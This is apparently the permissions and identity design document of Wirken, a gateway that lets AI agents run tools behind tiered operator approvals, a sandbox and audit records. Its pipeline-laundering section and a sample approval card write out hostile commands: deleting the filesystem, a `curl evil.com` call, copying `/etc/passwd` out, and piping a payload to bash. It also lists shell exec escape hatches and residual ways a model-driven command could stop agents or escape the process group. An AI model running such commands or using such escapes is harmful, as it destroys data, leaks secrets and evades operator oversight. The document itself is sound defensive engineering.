# Permissions and Identity

How Wirken maps platform user identity to authorization decisions.

## What exists today

### Three-tier permission model, scoped per agent

Every tool action falls into one of three tiers:

- **Tier 1, always allowed.** Workspace file access, channel converse, web search, and the `http_request` built-in. Tier 1 on `http_request` means it adds no prompt; authorization is the skill's own `permissions` block, enforced as hard refusals at the gate and by `EgressClient`.
- **Tier 2, prompts unless the operator has recorded a grant.** The 23 shell-inspection verbs on the allowlist (see below). An approval answered at a prompt covers that one call. A grant is recorded with `wirken permissions approve`, for a channel (30 days by default) or for one session. The action types for external file access and cross-conversation messages are also Tier 2; no built-in tool produces them. Every other shell verb is Tier 3.
- **Tier 3, always prompt.** Destructive file operations, network requests (per domain), credential access, cron create, MCP tool calls, cross-channel memory reads, imported-archive reads and searches, any unregistered tool name, and every shell verb outside the Tier 2 allowlist. Skill installation is not on this list and is not tier-gated: `Action::SkillInstall` was removed because the CLI install path never reached it, and installs gate on signature verification instead.

### Shell exec allowlist

Shell exec is Tier 2 only for verbs on an explicit allowlist:

```
ls cat head tail grep diff cmp stat wc
readlink realpath basename dirname
pwd whoami id uname hostname date echo printf which type
```

Every verb is pure inspection, identity, or path math with no documented exec escape hatch and no option that writes a file. Every other exec prefix is Tier 3 and prompts on each invocation. That includes shell wrappers (`sh`, `bash`, `env`, `xargs`, ...), language interpreters that can eval (`python -c`, `node -e`, `perl -e`, `ruby -e`, `lua`, `awk`, `sed` with GNU `s///e`), build / deploy tools (`make`, `cargo`, `docker`, `kubectl`, `git`), exec-hatch-bearing inspection tools (`rg --pre`, `sort --compress-program`, `find -exec`, `less`/`more`/`man` via `!` and `$PAGER`), and inspection tools that write files (`tree -o`, `file -C`).

The allowlist is curated in `crates/gateway/src/permissions.rs::TIER2_ALLOWLIST`. Adding a verb requires reviewing its man page for exec escapes of the kinds listed above.

Matching is on the canonical form of the first whitespace token. A bare token keeps its lexical form, so `LS` matches `ls`. A token carrying a path separator is resolved on the filesystem first and classified on the real file's basename (`resolve_exec_pattern`, `crates/agent/src/tool.rs`), so `/usr/bin/ls` matches `ls`, `./ls` matches `ls` only when it resolves to a file named `ls`, a symlink named `ls` pointing at `bash` lands on Tier 3, and a path that does not resolve falls to the Tier 3 sentinel. The basename is then lowercased (`canonical_exec_prefix`, `crates/gateway/src/permissions.rs`).

### Pipeline / chain laundering

Token-prefix matching alone would let an allowlisted lead verb hand control to a non-allowlisted one downstream of the tier check: `echo "rm -rf /" | bash`, `pwd && curl evil.com`, `cat /etc/passwd > /tmp/leak`, or any multi-line command body fed to a shell. Before tier classification, `tool_to_action` scans the raw command for shell metacharacters (`| ; & $( ` `` ` ` `` ` > < \n`); any presence forces a sentinel pattern (`:pipeline:`) that cannot match the allowlist, so the action lands on Tier 3 and prompts on every invocation. `&&`, `||`, `>>`, `<<` are covered by their single-character prefixes.

Edge case not handled here: a bare shell binary as argv (`bash` alone, no metacharacters, no script argument) executes whatever stdin is piped to it. argv-only inspection cannot see the stdin source. In practice the producer would itself contain a metacharacter and be caught by this list; pure argv-only `bash` with externally-attached stdin is not a shape the agent can produce through `exec`.

### Where approvals live

Approvals are stored in `~/.wirken/permissions.db` keyed on `(action_key, agent_id, channel)`. The gate reads the channel from the session (`{agent}/{channel}/{conversation}`), so a grant on Slack does not apply on Telegram or in the terminal. The `action_key` for a shell exec is the canonicalized prefix, so `ShellExec { pattern: "ls -la /" }` stores `shell:ls`. The argument tail is not part of the key; a single `shell:ls` approval applies to every later `ls`-prefixed invocation until its window closes.

On open, `PermissionStore::sweep_stale_grants` removes every row the gate cannot act on: keys that are not storable under the current tier model (including `shell:<prefix>` rows whose prefix is no longer Tier 2 eligible, such as `shell:git`, `shell:kubectl`, `shell:make`) and grants whose window has closed. Operators see a single log line at startup counting each kind. The gate would have ignored those rows anyway; the sweep keeps `wirken permissions list` honest. See "Rows an upgrade leaves behind" below.

`wirken permissions list --agent work` prints all approvals for an agent, with their channels. `wirken permissions revoke <key> --agent work --channel slack` removes one.

### Every action keys under a namespace

An action key is what the gate matches, what a stored grant is recorded
under, what the approval prompt shows, and what every denial row carries.
Each `Action` variant maps to one explicitly:

| Namespace | From |
| --- | --- |
| `shell:<verb>` | `ShellExec`, with the command canonicalised to its verb. A command carrying a shell metacharacter collapses to the sentinel `shell::pipeline:`. |
| `file:<path>` | `ExternalFileAccess` |
| `cross-conversation` | `CrossConversationMessage` |
| `mcp:<tool>` | `McpToolCall` |
| `tool:<name>` | `UnknownTool` |
| `cross_channel_memory:<from>` | `CrossChannelMemoryRead` |
| `imported_chat:<source>` | `ImportedChatRead` |
| `imported_search:<source>`, `imported_search_corpus` | `ImportedChatSearch`, scoped and unscoped |
| `network:<domain>` | `NetworkRequest` |
| `workspace_file`, `channel_converse`, `web_search`, `http_request`, `destructive_file_op`, `credential_access`, `cron_create` | The parameterless actions |

Eight of those keyed through the derived `Debug` form until 1.24.0, which made the key a Rust
identifier: it moved when a variant was renamed, and
`NetworkRequest` rendered as `NetworkRequest { domain: "x" }`, braces and
quotes included. None of the eight is storable, so no grant was orphaned by
naming them; what changed is the key an operator is shown and the key
written to the chain. A test formats every variant's key and refuses one
containing a brace or a parenthesis.

### Only Tier 2 keys can be stored

`permissions.db` accepts a grant only for an action key that is Tier 2: a shell verb on the Tier 2 allowlist, `file:<path>`, or `cross-conversation`. Every other key is refused at write time.

Tier 3 keys are refused because the gate answers Tier 3 without consulting storage at all, so a stored row would never be read while still listing in `wirken permissions list` as though the operator had pre-approved something. Tier 1 keys are refused for the mirror reason: Tier 1 is allowed without a lookup, so the row is equally inert.

The rule is an allowlist of storable shapes rather than a denylist of unstorable ones. A key namespace added later is refused until it is named here deliberately.

The same allowlist governs session-scoped grants. A session grant is bounded by session lifetime rather than by a window, so it leaves no stale row to mislead `wirken permissions list`, but the gate treats a session hit as allowed, which would make a session-scoped Tier 3 key a standing pre-approval for an action whose whole definition is that it prompts every time. So the write refuses it, and the gate consults the session cache only for Tier 2. "Tier 3 always prompts" therefore holds at both ends: nothing can record such a grant, and a grant recorded some other way would allow nothing.

### Grant expiry

A persisted grant carries an `expires_at`. When the gate reads a grant whose window has closed it drops the row and falls back to prompting, and the action stays at prompt-on-every-call until the operator grants it again.

**Expiry is observed, not scheduled.** Nothing runs at the moment a window closes. A lapse is noticed at one of two points: the next call that consults the grant, or the next time the store is opened, which sweeps lapsed rows (see below). A grant on a key nothing calls, in a `wirken run` daemon that stays up for a week, lapses on paper and is noticed when that daemon restarts. Do not read `PermissionGrantExpired` timestamps as a schedule of when grants ended; read `expired_at` on the row for that, and the row's own `ts` for when it was noticed. The `detected_by` field says which of the two points did the noticing.

The default window is 30 days. To change it, set `default_expiry_days` in `~/.wirken/permissions.json`:

```json
{ "default_expiry_days": 7 }
```

An unreadable, unparseable, or absent file means 30 days, and an unrecognised key is named in a warning and ignored rather than failing startup. A single grant can override the default in either direction:

```
wirken permissions approve shell:ls --agent work --channel terminal --expires-in-days 1
```

The default is what an operator gets when they say nothing, not a ceiling on what they can ask for. Zero days is refused at both levels: it stores a grant that has already expired by the time the gate reads it, which reads as a live grant in `wirken permissions list` while prompting on every call. To stop granting an action, revoke it.

`--expires-in-days` does not apply to `--session` grants and is refused alongside it: a session-scoped grant is cleared on session end, not on a date.

### Rows an upgrade leaves behind

The Tier 2 rule above governs writes. It does nothing about rows already in `permissions.db`, and there are two kinds worth removing:

- Keys that are not storable under the current tier model. Older builds accepted `mcp:`, `tool:`, `wasm:`, `imported_chat:`, `imported_search:` and `imported_search_corpus`, and the Tier 2 flip from a denylist to an allowlist stranded `shell:git`, `shell:kubectl`, `shell:make` and the language interpreters. None of these were ever read by the gate.
- Grants whose window closed with nothing having called them. `check` only drops a lapsed row when something consults it, so a grant on an unused key stays in the table indefinitely.

Both printed in `wirken permissions list` as though they were grants, which is a false floor: the list overstated what was approved.

Grants written before grants were keyed per channel are removed too, each with a `PermissionGrantPruned` row with no channel. Grant them again on each channel they should apply on.

`PermissionStore::open` sweeps them, so the table is honest from the moment it opens rather than from the first call that happens to touch each key. Each removal gets an audit row (`PermissionGrantPruned` or `PermissionGrantExpired`, see below), and the CLI prints a one-line summary when a sweep removed anything. The sweep is idempotent; a second open reports nothing.

### What the chain records about a grant

Seven events, so a reviewer can tell seven different situations apart.

| Event | Means |
| --- | --- |
| `PermissionApproved` | A grant was written where none existed. Carries the `tier` granted and the `expires_at` written, so the row says what was granted and for how long without a lookup against the store. `approved_by` is the decider's verified identity (a channel approver's platform user id, `operator:<key id>`, `webchat:<label>`), and `approver_display` the unverified name beside it; see [audit-cli.md](audit-cli.md). |
| `PermissionRevoked` | An operator took a grant back. Carries `revoked_by` and the `tier` and `expires_at` the row held, which is the only surviving record of what was removed. |
| `PermissionApprovalRefused` | A decision arrived from a caller the gate would not take it from: someone not on the channel's approver list, another channel's request, or another conversation's. Written on the session that raised the request. Carries `request_id`, `caller`, `reason` and `channel`, and `actor_id`, the presser's platform user id, when an adapter relayed it. The attempt is recorded whether or not it succeeded, so enumerating request ids leaves a trail. |
| `PermissionRenewed` | A grant was written over one that was already there. Carries `previous_expires_at` alongside `expires_at`. |
| `PermissionGrantExpired` | A grant was found lapsed and dropped. Carries the `expired_at` the row held. `detected_by: tool_call` means a call hit it, and the tool and tier are on the row; `detected_by: store_open` means the sweep found it, with no tool and no tier because no call was involved. |
| `PermissionGrantPruned` | A grant was dropped because its key is Tier 1 or Tier 3 and the gate could never read it. Nothing ran out. Sweep only. |
| `PermissionDenied` | The call was refused. A denial someone made carries `denied_by` and `denier_display`. |

The store keeps one row per key and renewal overwrites in place, so `previous_expires_at` on a renewal row is the only surviving record of the window that was discarded. A key granted once and renewed twenty times is otherwise indistinguishable from one granted yesterday.

`PermissionGrantExpired` is the row that separates "the operator granted this and the window ran out" from "the operator never granted this". Both reach the agent as the same prompt, and only one is worth investigating.

Operator grants made out of band of any conversation (`wirken permissions approve` without `--session`) are recorded under the `gateway-permissions` sentinel session, alongside the existing `gateway-hooks` and `gateway-mcp` lanes. They do not appear in `wirken sessions list`.

### What an approval prompt shows

The tool name and the tier do not describe the call. The action key is a
classification, not a command: every command carrying a shell
metacharacter collapses to `shell::pipeline:`, so the key alone cannot
tell `cat a | bash` from `cat b | bash`. Every approval surface renders
one card from the fields the gateway sends, the same lines in the same
order with the same labels:

```text
request: agent default requests exec (tier3)
request id: 3f9a52c1-0b7e-4c2d-9a10-5e6f7a8b9c0d
action key: shell::pipeline:
arguments: {"command": "cat ./payload.sh | bash"}
runs: runs in sandbox container (exec_only, read-only root, workspace at /workspace, no network)
runtime: Docker default runtime (runc)
in reply to: summarise the release notes
model's claim (unverified): Just checking the build script so the summary is accurate.
```

- `request`: the agent asking, the tool, and the tier as the gateway
  labels it, in parentheses.
- `request id`: the id the gateway minted for this ask, a random UUID
  the model is never given. A typed answer carries its first four hex
  characters, or more of it when two pending asks share them, and the
  full id decides which ask it answers. `wirken ask`, which mints no id
  and prints nothing the model wrote until the turn ends, has no such
  line; `wirken permissions pending show` prints the id above the card.
- `action key`: what the gate matched and what a stored grant would be
  recorded under.
- `arguments`: the arguments the model sent, verbatim. This is what will
  run if approved. An action with no call behind it, such as sandbox
  egress asking about a destination the key already names, reads
  `(none; the action key is the whole ask)`.
- `runs`: for an `exec`, where the command runs if approved: a sandbox
  container, with its mode and network, or `runs on this host as
  <user>` under `mode: off`. It is built from the settings the `exec`
  will use, the agent's loaded sandbox configuration and the channel's
  egress policy for the turn, not from `sandbox.json` as it reads now,
  which can have been edited since. The network part says what the
  command reaches: `no network`; under an egress allowlist, `network
  only to <hosts> through the egress proxy, each request asked of the
  operator` (`any public host` for a `*` list); under egress mode
  `open`, `no network: open egress is refused once a session has read
  exec output`; or `unrestricted network` when `"network": true` is set
  and no channel policy applies.
- `runtime`: for an `exec`, the container runtime the gateway's sandbox
  settings give it, in words: `gVisor (runsc)` under `"mode": "gvisor"`,
  `Kata Containers (kata), a virtual machine` under `kata`, `Docker default
  runtime (runc)` under `exec-only`, `this host under Landlock` under
  `landlock`, `this host, no container` under `off`. There is no fallback between them: a `gvisor`
  mode whose `runsc` runtime is missing refuses `exec`. The gateway
  sends the value; a value the surface does not know is shown as sent.
- `in reply to`: the message that triggered the turn.
- `model's claim (unverified)`: what the model said in the same message
  as the call. It is the model's own account and not a description:
  reading it against the arguments is the decision. A surface that can
  style text draws it apart from the lines above, which are what the
  gateway established; one that cannot labels it exactly so. The
  arguments are never labeled a claim.

A line the ask does not have is left out: `runs` and `runtime` for a tool
other than `exec`, `in reply to` for a system-driven turn, the claim for
a model that sent calls and no text. Blank lines are never printed.

A Telegram, Signal or Discord card posted in the channel's approval chat
for a request raised in another conversation, such as a DM to the bot or
another group, leaves out `in reply to` and the model's claim, and ends
with one line in their place:

```text
context: from another conversation; its text is not shown here
```

The gateway leaves both texts out of the frame it sends the adapter, so the
approval chat is never sent them. Everything else stays on the card,
`arguments` included: every approver in the approval chat reads the
command, and whatever an argument quotes from the conversation. A request
raised in the approval chat itself, or in a sub-agent's session under one,
gets the whole card. `wirken chat`, WebChat, `wirken ask` and `wirken
permissions pending show` show the whole card, and the pending queue and
the audit rows keep both texts as before.

Everything on the card except the tier is model output or an inbound
message, so every value is cleaned the same way before it is shown:
escape sequences are stripped, line breaks are folded, and a value past
2000 characters is cut with a marker. An argument cannot repaint the
line above it or write a second line that reads as a label. A literal
`approve? [y/N]:` inside the arguments survives, after `arguments:`,
because it is part of the command being approved.

The arguments are never approved from a cut card. A call whose arguments
are past 2000 characters is refused before any surface is asked: the
`PermissionDenied` row carries `denial_reason`
`arguments too long to show for approval`, and the tool result tells the
model that a shorter call can be asked. A call that a standing grant decides
is shown to nobody, so the rule does not apply to it: an `exec` inside a Lyrik
run's sign-off envelope runs whatever its length, with the whole command on
its `assistant_tool_calls` row. The chat screen gives the
arguments every row they need, and a card that does not fit the terminal
takes a refusal and no approval until it does.

The surfaces, and what each adds after the card:

- `wirken ask` on the CLI prints the card to stderr, then `approve?
  [y/N]:`.
- `wirken chat` draws the card from the `ApprovalRequest` frame the
  gateway sends the terminal, the claim set apart, then `Type y <code>
  and Enter to approve; n, a reason, or anything else refuses.`, the code
  being the first four hex characters of the request id.
- WebChat draws the card from the `ApprovalRequest` event: what the agent
  wants, the command, Allow and Deny, and the time left, with the card's
  lines and the claim set apart in a fold under them. The pending queue
  carries the same fields, so a card restored after a browser reload shows
  what the live one showed.
- `wirken permissions pending show` prints the request id, when it was
  made and its age, then the card.
- Telegram and Signal receive the card in the channel's own text dialect
  (HTML on Telegram, every value escaped; plain text on Signal), then the
  channel's way of deciding: buttons on Telegram, `!approve <code>` /
  `!deny <code> [reason]` on Signal, the code being the first four hex
  characters of the request id. Discord receives it with Approve and
  Deny buttons, disabled once the gateway accepts a decision. These are the channels
  `wirken run` attaches a channel approval gate to.
- A session on any other channel, Slack included, prompts on the CLI
  surface: the request appears in `wirken permissions pending list` and is
  decided with `wirken permissions pending approve` or `pending deny`.
  Nothing is posted in the channel, and a request nobody decides within the
  CLI gate's timeout resolves to deny.
- A tool call a proxy client makes at the MCP endpoint is asked on the CLI
  surface too. It has no message it answers, and is denied after 300 seconds
  (`WIRKEN_CLI_APPROVAL_TIMEOUT_S`) if nobody decides
  ([proxy-mcp.md](proxy-mcp.md#the-gate)).

A `wirken lyrik run` asks in a shorter form, because its triggering message
is the staged walk text, which says nothing about the one command being
asked. The prompt is who is asking and the exact command `exec` will run:

```text
wirken lyrik: sink-walk wants to run:
  git log -p -- src/auth.c
approve? [y/N]:
```

The command is cleaned the same way, so it occupies its one line and no
other.

### Platform sender identity is admitted and audited, not authenticated

Each channel adapter extracts the platform sender identity on every inbound message and forwards it to the gateway over the IPC frame:

- **Slack**: `user_id` (e.g., `U04ABCD9`).
- **Teams**: Bot Framework activity sender id. The `tenant_id` is also captured in the message metadata JSON.
- **Matrix**: MXID (e.g., `@alice:matrix.example.com`).

Before anything else, the gateway checks the sender id, and the conversation id, against the inbound sender allowlist for the channel (`InboundGate::check`, `crates/gateway/src/sender_registry.rs`, called from `handle_action` in `crates/cli/src/commands/run.rs`). A message neither admits is dropped before the injection scan, the inbound row, the session and the route, and leaves an `inbound_sender_refused` row instead; a channel with no entries admits nobody. The id is the one the platform reported to the adapter: Wirken trusts the platform's account and does not authenticate the person behind it. See [channels.md](channels.md#who-reaches-the-agent).

For an admitted message, the gateway writes this to the audit log as the `actor_id` of the `message.inbound` event, with `actor_kind: user` (`AuditEvent` in `crates/audit/src/event.rs`, written by `handle_action` in `crates/cli/src/commands/run.rs`). The full event carries actor kind and id, action, target, channel, conversation id (as session), and a detail payload.

Past admission, the sender id does not flow into the permission check. Permission lookups key on `(action_key, agent_id, channel)`. An approval answered at a prompt covers that one call. A grant recorded with `wirken permissions approve --session` ends with the session. So does a grant from WebChat's "Allow <verb> in this chat": offered and accepted only for a shell command on the inspection allowlist running in the sandbox, recorded on the chat's session as the login that made it, and turned off one key at a time with a `session_grant_revoked` row that a rebuild honours. A grant recorded with `wirken permissions approve --channel` covers every admitted sender on that agent and channel until it expires or is revoked ([threat-model.md](threat-model.md#senders-and-approvals)). Only Tier 2 keys are stored; a Tier 3 verb such as `terraform` prompts on every call.

### Sub-agent ceilings

A parent's registration declares a `SubagentCeiling` per allowed child (tool
allowlist, max permission tier, max rounds, max runtime), which the LLM cannot
widen. The ceiling and the `spawn_subagent` flow are owned by
[multi-agent.md](multi-agent.md#sub-agent-orchestration).

What belongs here is the gate's half. The gate takes the session id and the
logical agent id as separate arguments: session-scoped grants key on the
session, persisted grants key on the agent. A child's session id is its
parent's with a `#sub-N` suffix and its agent id is whatever config it was
woken as, so neither kind of grant reaches it from its caller.

This used to be one argument. The runtime passed its session id and the store
recovered an agent from it by taking the prefix before the first `/`, which
for a child is the parent's agent id. A child was therefore checked against
its caller's persisted grant set, and its own configured agent id never
reached the store. The tier ceiling narrowed that but did not close it: a
ceiling of `tier2` still admitted every Tier 2 grant the parent held.

Grants do not compose in the other direction either. A child's grant applies
to the child alone, and a parent gains nothing from what its children are
allowed. There is no intersection logic; each agent is checked against itself.

An agent that was never told which logical agent it is gets no persisted
grants and prompts for every Tier 2 action. That is the safe direction, and it
means a caller building an agent directly must name it (`set_agent_id`) right
after constructing it with its permission store, before any action is gated.
The factory does this at wake for every agent it produces, sub-agents included.

### Org-level tool policy

The pulled org config (`wirken setup --org <url>`) deserializes `permissions.allowed_tools`, `permissions.blocked_tools`, and `permissions.sandbox_mode` into `OrgPermissions`. All three are enforced:

- `sandbox_mode`. `apply_org_config` writes `sandbox.json` in the data directory; `wirken run` re-reads it on every gateway start. Valid values are `off`, `exec-only`, and `gvisor`; any other value is refused when the file is loaded, with an error naming it, and the gateway does not start.
- `allowed_tools` and `blocked_tools`. Persisted to `tool_policy.json` in the data directory when at least one list is non-empty. `wirken run` loads the file and injects it into every waked agent. The check sits in `crates/agent/src/runtime.rs::execute_tool` ahead of the tier permission check: a call to a name in `blocked_tools` fails before dispatch; a call to a name not in `allowed_tools` fails before dispatch when `allowed_tools` is non-empty; `blocked_tools` wins when a name appears in both. Denials are written to the session log as `PermissionDenied` events with `denial_source: "org_policy"` (`tier` is null for these rows; the org-policy classification lives on `denial_source`, not `tier`).

### Stopping an agent

```bash
wirken agents stop <id> [--revoke-all]
wirken agents resume <id>
```

`stop` writes the agent into a stopped set in `permissions.db`. The gate reads
the set on every check and never caches it, so a stop holds at once, with the
gateway down, and across restarts, until `resume` clears it. While an agent is
stopped nothing runs under its id:

- A message to it is refused: a `message.refused` row with `reason`
  `agent_stopped` follows its `message.inbound` row, no reply is sent, and
  nothing is queued. `wirken chat` is told: the refusal and its reason show
  in the transcript, and the chat takes the next message, so one sent after
  `resume` goes through. WebChat answers 409, and its notice names
  `wirken agents resume <agent>`.
- A cron firing for it is skipped with a `cron.skipped` row, not deferred.
- A turn does not start, and a turn already running ends before its next
  model call (including compaction summaries) or tool call.
- A parent's `spawn_subagent` of it returns `Agent stopped: '<id>' was
  stopped by the operator`, the way a denied tool returns `Permission denied`,
  and the parent goes on with its turn.
- The MCP proxy does not start its servers. A proxy that cannot read the
  stopped set at its start starts no agent's servers, as the gateway reads an
  unreadable store as stopped.

When the gateway is running, `stop` also acts on it at once, over
`gateway-permissions.sock`: each pending approval of the agent is denied with
`denial_reason` `agent stopped`, its running turns end, which removes their
`exec` containers and kills their host process groups, its cached
session-scoped grants are dropped, and the MCP proxy stops its servers. A tool
call a turn was in when it ended gets a `tool_result` with the
`PARTIAL_RESULT_LOST:` prefix then, as a wake writes for an interrupted
round.
`resume` has the proxy load and supervise them again, as at its start.

A stop always drops the agent's session-scoped grants, and writes the
tombstones that keep a later wake from replaying them. Persisted grants stay
unless `--revoke-all` is given. Stopping a parent ends its running turn and
with it any child running inside that turn, but writes nothing against the
children's own ids and leaves their grants alone; a child is stopped by its
own id.

Each command is one `agent_stopped` or `agent_resumed` row on the
`gateway-operator` lane, sealed by a chain head, and both refuse inside a
Wirken `exec`. Under the sandbox the model cannot reach either: the container
has no `wirken` binary and no data directory. Under `sandbox.json`
`mode: off` a command the operator approves runs at the wirken UID and can
clear the `WIRKEN_EXEC` marker, so a model-driven `exec` can stop or resume
an agent; that is the same residual as a `setsid` child escaping the process
group.

### Rolling back what an agent wrote

Stopping an agent holds it; what it already changed stays changed. So that a
change can be undone, `write_file` and `exec` keep the content they replace in
the agent's workspace:

- `write_file` keeps the file it is about to overwrite, then writes. A file
  whose content cannot be kept is not written, and the call fails saying so.
- `exec` walks the workspace before and after the command and keeps the
  content of every file whose size or times moved. The walk leaves out
  `.git`, `node_modules`, `target`, `.venv` and `__pycache__` at any depth,
  does not follow links, and reads only files changed since the last walk.
  A file over 64 MiB is watched by its size and times and not kept.

Each call that changed something writes one `workspace_changed` row on its
session's lane, after the call, naming each file with the SHA-256 of its
content before and after. A walk over 20,000 files or 512 MiB of changed
content, or a workspace that cannot be read, writes a `workspace_unobserved`
row with the reason instead.

Kept content is under `workspace-history/` in the data directory, one file per
content, named by its hash and encrypted with XChaCha20-Poly1305 under a key
of its own. Each key is in `workspace_history_keys.db`, wrapped under the
vault entry `workspace-history-key`, which `wirken run` makes on first use.
Reading kept content takes the vault and both: back them up together. With
the vault locked at start nothing is kept, and the gateway logs that it is
not. `wirken sessions redact <session> --reason <why>` rewrites the
session's rows and destroys the keys of the content its `workspace_changed`
rows name, removing their files ([audit-cli.md](audit-cli.md#redaction)).

An image `generate_image` saves keeps what it replaces the way `write_file`
does.

What is not kept: a change made by anything other than `write_file`, `exec`
and `generate_image` (the operator's own edits), a change
an `exec` makes between two of its own writes to one file, and files under
the left-out directories. Kept content stays until it is redacted. No
command prunes the audit log's rows.

```bash
wirken agents rollback <id> [--session <lane>] [--to <seq>] [--dry-run] [--force]
```

`rollback` reads the agent's `workspace_changed` rows, every session's or
one's, newest first, and puts each file they name back to what the oldest of
those changes replaced. `--to` keeps only the rows of `--session` numbered
after it. For each file:

- If it is what one of the changes left, its earlier content is written back,
  through a file beside it renamed over it. A file the changes made is
  removed.
- If it was changed since, by the operator or anything else, it is a conflict:
  left as it is and named in the output. `--force` writes the earlier content
  over it anyway, but never removes a file whose content no change left.
- If its earlier content is not kept, because a redaction destroyed it or it
  was never kept, it is left and named.
- If it is already as it was, it is counted and left.

A file no row names is never touched, and a row naming a path outside the
workspace or under a left-out directory is skipped. `--dry-run` prints the
same and changes nothing. Running it again after it finished changes
nothing.

`rollback` is an operator command. It runs at a terminal, refuses inside a
Wirken `exec`, and has no route from a channel, WebChat or a tool. It opens
the vault for the history key. Each run that is not a dry run is one
`workspace_restored` row on the `gateway-operator` lane, sealed by a chain
head, naming each file put back with its hash before and after, the
conflicts and the files unavailable. Stop the agent first: a turn that runs
during a rollback can change a file again.


### Channel process isolation

Each adapter runs in its own OS process with a distinct ed25519 IPC identity. A compromised adapter can only deliver inbound frames for its own channel and request outbound sends for its own channel. It cannot invoke tools directly, cannot read other channels' sessions through the IPC surface, and cannot request other channels' credentials through the IPC surface.

Process isolation is not credential ACL. The vault itself does not enforce per-process access: a process with access to `~/.wirken/vault.db` and the device key can retrieve any credential by name. The isolation is that an adapter never opens the vault: the gateway hands it a fixed set of its own channel's entries on stdin.

## Downstream identity

The gateway acts on a downstream system through a connector identity: a
service account, an API key, a vault-held credential. The downstream sees that
identity and not the person whose message set the action in motion, so it
cannot apply that principal's authorization or record who really acted.

One path is the exception. A client of the proxy's MCP endpoint that presents
a JWT of the organization's identity provider, calling an MCP server whose
signed entry asks for it, reaches that server with a token the identity
provider exchanged the JWT for (RFC 8693), and the downstream sees the
caller's subject ([proxy-identity.md](proxy-identity.md#token-exchange)).
Channel senders, the agent's own calls and `http_request` still act as the
connector.

Attribution on Wirken's own chain is closed: `sender_id` rides the LLM call
boundary, so `LlmRequest` and `LlmResponse` carry the platform-side sender
alongside the inbound and tool-facing rows that already did. It is `None` for
operator-originated sessions (CLI, cron, subagent recursion), never an empty
string. Nothing on the wire to the provider carries it.

## Identity scope

Wirken is not an identity provider
([threat-model.md](threat-model.md#senders-and-approvals)). It issues no identities for people, manages no user
accounts and has no login flow for them. There is no SAML and no SCIM. The two
credentials it issues are its own: a WebChat login for the operator and a
proxy token for a client program ([proxy.md](proxy.md)).

It verifies OIDC tokens at the proxy listener and nowhere else. A client there
can present a JWT from the organization's identity provider in place of a
proxy token; Wirken checks it against the issuer's keys and gives the caller
the grants the operator mapped it to
([proxy-identity.md](proxy-identity.md)). The identity is the issuer's:
Wirken issues no token for it. For an MCP server whose signed entry asks for
it, Wirken exchanges the caller's JWT at the issuer's token endpoint for a
token of the server's audience, and the server is called with that
([proxy-identity.md](proxy-identity.md#token-exchange)). Any other downstream
system still sees Wirken's credential.

Platform sender identity is checked against the inbound sender allowlist and
recorded on every inbound audit event; it is not an identity Wirken
authenticates.
